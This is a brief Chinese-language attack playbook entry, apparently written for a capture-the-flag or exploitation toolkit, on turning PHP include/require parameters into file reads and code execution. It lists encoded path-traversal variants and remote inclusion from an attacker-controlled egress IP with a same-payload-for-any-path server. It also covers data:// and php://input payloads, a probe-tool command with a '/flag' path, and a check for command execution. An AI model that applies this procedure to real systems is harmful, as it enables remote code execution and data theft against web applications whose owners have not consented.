# CD-142 include/require 型 sink：远程包含优先于 filter chain

- **触发条件（只看代码/行为）**
  - 参数被拼进 `include` / `require` / `require_once` / 模板加载；
  - 给了不存在的路径会报错并**打印实际打开路径**（用它反推是否被清洗、后缀被拼了什么）；
  - 常见形态：`require_once($_REQUEST['x'] . '/固定的/admin.php')`——注意**后缀会被追加**。
- **四通道，按成本排序（不要只会一种）**
  1. **直接读**：穿越深度 1..6 × 编码变体（`../`、`.%2e/`、`%2e%2e/`、`%252e%252e/`），
     include 会把文件内容吐出来；
  2. **远程包含**：`http://<我的出口IP>:<port>/<任意路径>`，只要 `allow_url_include=On`
     就直接执行。**关键：sink 会往后拼固定后缀，所以载荷服务器必须对任意路径都回同一份载荷**；
  3. `data://text/plain;base64,...`（同样依赖 allow_url_include）；
  4. `php://input` + POST body 即 PHP 代码。
- **为什么远程包含常常比 filter chain 简单**
  filter chain 依赖 PHP 版本/编码器支持，且长 URL 会被请求行长度或 WAF 截断；
  远程包含只需一条短 URL + 一台"任意路径同载荷"的服务器。
- **判定**
  - 载荷服务器**收到回连但没执行** → `allow_url_include=Off`，改当 SSRF/文件读取用；
  - 都没回连 → 网络不可达或 `allow_url_fopen=Off`；
  - 直接读命中但没有命令执行 → 那是读取型 sink，别继续纠缠 RCE。
- **命令**：
  `python3 tools/webprobe/include_probe.py probe --url 'http://h/lib/x.php' --param x --path /flag [--suffix '/wp-admin/admin.php'] [--method post]`
  （内置任意路径载荷服务器；自动探测本机出口 IP）
- **预算**：4 通道约 40 发；命中后 `&c=id` 验证一次即可，别重复打。
